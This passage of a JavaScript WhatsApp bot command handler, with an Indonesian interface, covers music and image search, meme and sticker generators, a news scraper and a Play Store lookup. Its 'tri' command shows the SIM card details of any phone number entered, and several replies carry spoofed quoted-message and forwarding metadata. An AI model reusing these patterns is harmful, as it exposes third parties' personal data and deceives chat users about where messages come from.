              teksHasilPencarianLaguMusik += `│ ⬡ ᴀʟʙᴜᴍ : \`${hasilLaguUtamaDitemukan.album?.name || 'ᴜɴᴋɴᴏᴡɴ'}\`\n`
              teksHasilPencarianLaguMusik += `│ ⬡ ʀɪʟɪꜱ : \`${hasilLaguUtamaDitemukan.release_date || 'ᴜɴᴋɴᴏᴡɴ'}\`\n`
              teksHasilPencarianLaguMusik += `╰─⬣`
            } else {
              teksHasilPencarianLaguMusik += `> ⬣ ᴍᴀᴀꜰ, ʟᴀɢᴜ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅᴀʀɪ ᴀᴜᴅɪᴏ ᴛᴇʀꜱᴇʙᴜᴛ.`
            }
            const kutipanPalsuPencarianLaguMusik = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilPencarianLaguMusik.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPencarianLaguMusik })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPencarianLaguMusik) {
          console.error(errorProsesPencarianLaguMusik)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SIMTHREE / TRI ] -----------------------\\

      case 'simthree':
      case 'tri': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴏᴍᴏʀ ᴛʀɪ (3) ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛʀɪ 08973965618`', msg)
        try {
          const tautanApiPengecekanNomorTri = `https://api.cuki.biz.id/api/tools/simthree?apikey=${cukiApiKey}&msisdn=${encodeURIComponent(text.trim())}`
          const responApiPengecekanNomorTri = await axios.get(tautanApiPengecekanNomorTri)
          if (responApiPengecekanNomorTri.data && responApiPengecekanNomorTri.data.statusCode === 200 && responApiPengecekanNomorTri.data.success) {
            const dataInformasiNomorTri = responApiPengecekanNomorTri.data.results.data
            let teksHasilPengecekanNomorTri = `> 乂 *ᴄᴇᴋ ɴᴏᴍᴏʀ ᴛʀɪ\n\n`
            teksHasilPengecekanNomorTri += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴋᴀʀᴛᴜ* ]\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ɴᴏᴍᴏʀ : \`${dataInformasiNomorTri.msisdn}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ꜱᴛᴀᴛᴜꜱ ᴋᴀʀᴛᴜ : \`${dataInformasiNomorTri.cardStatus}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ꜱᴛᴀᴛᴜꜱ ʀᴇɢɪꜱᴛʀᴀꜱɪ : \`${dataInformasiNomorTri.activationStatus}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ᴍᴀꜱᴀ ᴀᴋᴛɪꜰ ꜱᴀᴍᴘᴀɪ : \`${dataInformasiNomorTri.actEndDate}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ᴛᴀɴɢɢᴀʟ ᴀᴋᴛɪᴠᴀꜱɪ : \`${dataInformasiNomorTri.activationDate}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ᴅᴇꜱᴋʀɪᴘꜱɪ : \`${dataInformasiNomorTri.prodDesc}\`\n`
            teksHasilPengecekanNomorTri += `│ ⬡ ɪᴄᴄɪᴅ : \`${dataInformasiNomorTri.iccid}\`\n`
            teksHasilPengecekanNomorTri += `╰─⬣`
            const kutipanPalsuPengecekanNomorTri = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilPengecekanNomorTri.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPengecekanNomorTri })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPengecekanNomorTri) {
          console.error(errorProsesPengecekanNomorTri)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ PIXELIMG / PIXELSEARCH ] -----------------------\\

case 'pixelimg':
      case 'pixelsearch': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇɴᴄᴀʀɪᴀɴ ɢᴀᴍʙᴀʀ ᴘɪxᴇʟ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘɪxᴇʟɪᴍɢ ᴍɪɴɪɴɢ`', msg)
        try {
          const tautanApiPencarianGambarPixel = `https://api.cuki.biz.id/api/tools/pixelimg-search?apikey=${cukiApiKey}&search=${encodeURIComponent(text.trim())}`
          const responApiPencarianGambarPixel = await axios.get(tautanApiPencarianGambarPixel)
          if (responApiPencarianGambarPixel.data && responApiPencarianGambarPixel.data.statusCode === 200 && responApiPencarianGambarPixel.data.success) {
            const arrayHasilPencarianGambarPixel = responApiPencarianGambarPixel.data.data.items || []
            if (arrayHasilPencarianGambarPixel.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ɢᴀᴍʙᴀʀ ᴘɪxᴇʟ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)

            const batas = arrayHasilPencarianGambarPixel.length > 3 ? 3 : arrayHasilPencarianGambarPixel.length
            const items = arrayHasilPencarianGambarPixel.slice(0, batas)

            const kutipanPalsuPencarianGambarPixel = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }

            const rich = new AIRich(sock)
            rich.setTitle(`𝗲𝗹𝘆𝗻𝗻 𝗮𝗶`)
            rich.setContextInfo({
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            })
            rich.addText(`> 乂 ᴘɪxᴇʟ ɪᴍᴀɢᴇ\n> ⬡ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ : \`${text.trim()}\``)

            for (let i = 0; i < items.length; i++) {
              const d = items[i]
              rich.addImage(d.imageUrl)
              rich.addText(`> ⬡ ᴊᴜᴅᴜʟ : \`${d.title}\`\n> ⬡ ᴀᴜᴛʜᴏʀ : \`${d.author.name}\`\n> ⬡ ꜱᴛᴀᴛɪꜱᴛɪᴋ : \`${d.stats.hearts} ʜᴇᴀʀᴛ | ${d.stats.comments} ᴄᴏᴍᴍᴇɴᴛ\``)
            }

            await rich.send(jid, { quoted: kutipanPalsuPencarianGambarPixel })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPencarianGambarPixel) {
          console.error(errorProsesPencarianGambarPixel)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SUSUTARO / SUSU-TARO ] -----------------------\\

      case 'susutaro':
      case 'susu-taro': {
        const _msgValsSusuTaro = Object.values(msg.message || {})
        const ctxInfoSusuTaro = _msgValsSusuTaro.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedSusuTaro = ctxInfoSusuTaro?.quotedMessage || null
        let imageUrlSusuTaro = text.trim()
        if (quotedSusuTaro && (quotedSusuTaro.imageMessage || quotedSusuTaro.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedSusuTaro.imageMessage || quotedSusuTaro.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          imageUrlSusuTaro = await uploadToImgBB(buffer)
        }
        if (!imageUrlSusuTaro) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ꜱᴜꜱᴜᴛᴀʀᴏ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ꜱᴜꜱᴜᴛᴀʀᴏ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/susu-taro?apikey=${cukiApiKey}&image=${encodeURIComponent(imageUrlSusuTaro)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜱᴜꜱᴜ ᴛᴀʀᴏ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TTP ] -----------------------\\

      case 'ttp': {
        const quotedMsgTtp = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedTextTtp = quotedMsgTtp ? (quotedMsgTtp.conversation || quotedMsgTtp.extendedTextMessage?.text || '') : ''
        const textTtp = text || quotedTextTtp
        if (!textTtp) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ɢᴀᴍʙᴀʀ ᴛᴇᴋꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴛᴘ ʜᴀʟᴏ ꜱᴇᴍᴜᴀ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/ttp?apikey=${cukiApiKey}&text=${encodeURIComponent(textTtp)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ᴛᴛᴘ\n> ᴛᴇᴋꜱ : \`${textTtp}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ USTADZ ] -----------------------\\

      case 'ustadz': {
        const quotedMsgUstadz = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedTextUstadz = quotedMsgUstadz ? (quotedMsgUstadz.conversation || quotedMsgUstadz.extendedTextMessage?.text || '') : ''
        const textUstadz = text || quotedTextUstadz
        if (!textUstadz) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ǫᴜᴏᴛᴇꜱ ᴜɴᴛᴜᴋ ᴜꜱᴛᴀᴅᴢ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴜꜱᴛᴀᴅᴢ ꜱᴜʙʜᴀɴᴀʟʟᴀʜ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/canvas/ustadz?apikey=${cukiApiKey}&text=${encodeURIComponent(textUstadz)}`)
          if (response.data && response.data.statusCode === 200) {
            const resultUrl = response.data.results.url
            await sendImage(sock, jid, resultUrl, `> 乂 *ᴜꜱᴛᴀᴅᴢ ǫᴜᴏᴛᴇꜱ\n> ᴛᴇᴋꜱ : \`${response.data.text}\``, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ WANTED ] -----------------------\\

      case 'wanted': {
        const { url: imageUrlWanted } = await getImageUrlFromMsg(msg, text)
        if (!imageUrlWanted) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴋɪʀɪᴍ/ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ᴡᴀɴᴛᴇᴅ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ᴡᴀɴᴛᴇᴅ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/wanted?apikey=${cukiApiKey}&image=${encodeURIComponent(imageUrlWanted)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ᴡᴀɴᴛᴇᴅ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ WASTED ] -----------------------\\

      case 'wasted': {
        const { url: imageUrlWasted } = await getImageUrlFromMsg(msg, text)
        if (!imageUrlWasted) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴋɪʀɪᴍ/ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ᴡᴀꜱᴛᴇᴅ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ᴡᴀꜱᴛᴇᴅ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/wasted?apikey=${cukiApiKey}&url=${encodeURIComponent(imageUrlWasted)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ᴡᴀꜱᴛᴇᴅ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BRATVERMEIL ] -----------------------\\

      case 'bratvermeil': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴊᴀᴅɪɪɴ ꜱᴛɪᴋᴇʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.bratvermeil lu mah terserah gw mah cuki`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/brat/bratnime-vermeil?apikey=${cukiApiKey}&text=${encodeURIComponent(text)}`
          const response = await axios.get(apiUrl, { responseType: 'arraybuffer', timeout: 15000 })
          const imageBuffer = Buffer.from(response.data)
          const sharpModule = await import('sharp')
          const sharp = sharpModule.default || sharpModule
          const stickerRawBuf = await sharp(imageBuffer)
            .resize(512, 512, {
              fit: 'contain',
              background: { r: 0, g: 0, b: 0, alpha: 0 }
            })
            .webp({
              quality: 80,
              lossless: false
            })
            .toBuffer()
          const stickerBuffer = addExifToSticker(stickerRawBuf)
          await sock.sendMessage(jid, { sticker: stickerBuffer }, { quoted: msg })
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BRAT / PIXRY ] -----------------------\\

      case 'brat':
      case 'bratanime':
      case 'brathd':
      case 'bratvid':
      case 'bratvidhd': {
        const bratText = String(text || '').trim()
        if (!bratText) {
          return reply(sock, jid, `Gunakan: \`${prefix}${cmd} teks kamu\``, msg)
        }

        await reactLoading()
        try {
          // Seluruh alias Brat memakai satu provider yang sama agar tidak ada
          // ketergantungan Nexray yang tersisa. Endpoint ini mengembalikan media
          // gambar secara langsung, bukan JSON.
          const apiUrl = `https://api.pixxxry.eu.cc/sticker/brat?text=${encodeURIComponent(bratText)}`
          const { buffer: imageBuffer } = await fetchBratMedia(apiUrl)
          const stickerBuffer = await imageBufferToSticker(
            imageBuffer,
            config.sticker?.packname || 'ElynnBot Stickers',
            config.sticker?.author || 'elynn'
          )
          await sock.sendMessage(jid, { sticker: stickerBuffer }, { quoted: msg })
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `Brat gagal: ${apiErrorDetail(err)}`, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ BACABERITA ] -----------------------\\

            case 'bacaberita': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ.', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ʙᴇʀɪᴛᴀ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ.', msg)
        try {
          const { data } = await axios.get(text)
          const cheerio = await import('cheerio')
          const loadHtml = cheerio.load || (cheerio.default && cheerio.default.load)
          const $ = loadHtml(data)

          let title = $('h1.post-title').text().trim() || $('h1').first().text().trim() || 'Berita'
          let date = $('span.article-date').text().trim() || $('.post-date').text().trim() || $('.text-muted').first().text().trim() || ''


          let articleImage = null
          try {
            articleImage = $('article img').first().attr('src')
              || $('meta[property="og:image"]').attr('content')
              || null
            if (articleImage && articleImage.startsWith('//')) articleImage = 'https:' + articleImage
          } catch (e) {}


          const paragraphs = []
          const skipKeywords = ['baca juga', 'pewarta:', 'editor:', 'reporter:', 'copyright', 'all rights reserved']

          $('article p, .post-content p, .wrap__article-detail-content p, .article-content p, .entry-content p').each((i, el) => {
            const pText = $(el).text().trim()
            if (pText && pText.length > 20 && !skipKeywords.some(k => pText.toLowerCase().includes(k))) {
              paragraphs.push(pText)
            }
          })

          if (paragraphs.length === 0) {
            $('p').each((i, el) => {
              const pText = $(el).text().trim()
              if (pText.length > 60 && !skipKeywords.some(k => pText.toLowerCase().includes(k))) {
                paragraphs.push(pText)
              }
            })
          }

          if (paragraphs.length === 0) return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴀᴍʙɪʟ ɪꜱɪ ʙᴇʀɪᴛᴀ ᴅᴀʀɪ ʟɪɴᴋ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)


          let finalMsg = `> 乂 *𝗥𝗘𝗔𝗗\n\n`
          finalMsg += `╭─[ ✦ *${title.toUpperCase()}* ]\n`
          if (date) finalMsg += `│ 📅 ${date}\n`
          finalMsg += `╰─⬣\n\n`
          finalMsg += paragraphs.join('\n\n')
          finalMsg += `\n\n─────────────────────\n`
          finalMsg += `🔗 *ꜱᴜᴍʙᴇʀ ʙᴇʀɪᴛᴀ*`


          const sendOpts = {
            text: finalMsg.trim(),
            footer: `✦ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ`,
            nativeFlow: [{ text: `🌐 ʙᴜᴋᴀ ᴀʀᴛɪᴋᴇʟ ʟᴇɴɢᴋᴀᴘ`, url: text }]
          }

          if (articleImage) {
            sendOpts.image = { url: articleImage }
            sendOpts.caption = finalMsg.trim()
            delete sendOpts.text
          }
          await sock.sendMessage(jid, sendOpts, { quoted: fakeEventCombo })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴀᴍʙɪʟ ᴀᴛᴀᴜ ᴍᴇᴍᴘʀᴏꜱᴇꜱ ʙᴇʀɪᴛᴀ. ᴘᴀꜱᴛɪᴋᴀɴ ʟɪɴᴋ ᴠᴀʟɪᴅ.', msg)
        }
        await reactDone()
        break
      }

            //---------------------[ PLAYSTORE / PS ] -----------------------\\

            case 'playstore':
      case 'ps': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ǫᴜᴇʀʏ ᴀᴘʟɪᴋᴀꜱɪ / ɢᴀᴍᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘʟᴀʏꜱᴛᴏʀᴇ ꜰʀᴇᴇ ꜰɪʀᴇ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/apk/playstore?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            const validResults = results.filter(app => app.nama !== 'No name' && app.developer !== 'No Developer')
            if (validResults.length === 0) {
              return reply(sock, jid, `> ⬣ ᴀᴘʟɪᴋᴀꜱɪ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ: \`${text}\``, msg)
            }
            const topApp = validResults[0]
            let psText = `> 乂 *𝗣𝗟𝗔𝗬𝗦𝗧𝗢𝗥𝗘\n\n`
            psText += `╭─[ ✦ *ʜᴀꜱɪʟ ᴜᴛᴀᴍᴀ* ]\n`
            psText += `│ ⬡ ɴᴀᴍᴀ : ${topApp.nama.replace(/[\d\.]*star.*/g, '').trim()}\n`
            psText += `│ ⬡ ᴅᴇᴠᴇʟᴏᴘᴇʀ : ${topApp.developer}\n`
            psText += `│ ⬡ ʀᴀᴛɪɴɢ : \`⭐ ${topApp.rate2 || 'No Rate'}\`\n`
            psText += `│ ⬡ ʟɪɴᴋ : ${topApp.link}\n`
            psText += `╰─⬣\n\n`
            if (validResults.length > 1) {
              psText += `╭─[ ✦ *ᴀʟᴛᴇʀɴᴀᴛɪꜰ ʟᴀɪɴ* ]\n`
              validResults.slice(1, 6).forEach((app, idx) => {
                const cleanAppName = app.nama.replace(/[\d\.]*star.*/g, '').trim()
                psText += `│ ⬡ [${idx + 2}] ${cleanAppName}\n`
                psText += `│     ᴅᴇᴠ: ${app.developer} | ⭐ \`${app.rate2}\`\n`
              })
              psText += `╰─⬣`
            }
            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topApp.img } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}
            const interactivePlayStore = {
              body: { text: psText.trim() },
              footer: { text: `✦ ᴘʟᴀʏꜱᴛᴏʀᴇ ɪɴᴛᴇʟʟɪɢᴇɴᴄᴇ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ʙᴜᴋᴀ ᴅɪ ᴘʟᴀʏꜱᴛᴏʀᴇ`,
                      url: topApp.link,
                      merchant_url: topApp.link
                    })
                  }
                ]
              }
            }
            const msgPlayStore = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactivePlayStore
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgPlayStore.message, { messageId: msgPlayStore.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ OPENAPK ] -----------------------\\

      case 'openapk': {
